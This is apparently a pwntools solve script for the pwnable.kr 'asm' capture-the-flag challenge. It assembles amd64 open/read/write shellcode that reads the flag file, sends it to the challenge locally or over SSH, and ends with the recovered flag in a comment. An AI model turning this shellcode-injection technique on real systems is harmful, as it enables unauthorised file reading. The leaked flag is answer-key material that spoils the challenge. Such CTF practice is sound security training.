import argparse
import sys
sys.path.append('/home/coraline/CTF/pwn-dev/scripts/')
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'splitw', '-v', '-p', '90']
context.arch = 'amd64'

PROG = './asm'

def start():
    if args.r:
        return PwnSsh(['nc', '0', '9026'], 'asm', 'pwnable.kr', 2222, 'guest')
    else:
        return PwnLocal(PROG, args.d)

### ------------------ EXPLOIT ------------------ ###

filename = 'this_is_pwnable.kr_flag_file_please_read_this_file.sorry_the_file_name_is_very_loooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooooo0000000000000000000000000ooooooooooooooooooooooo000000000000o0o0o0o0o0o0ong'
data = 0x41414a00

shell = shellcraft.amd64.open(filename)
shell += shellcraft.amd64.read('rax', data, 0x40)
shell += shellcraft.amd64.write(1, data, 0x40)

shell = asm(shell)

r = start()

r.sla(b'shellcode: ', shell)

r.interactive()
# Mak1ng_shelLcodE_i5_veRy_eaSy
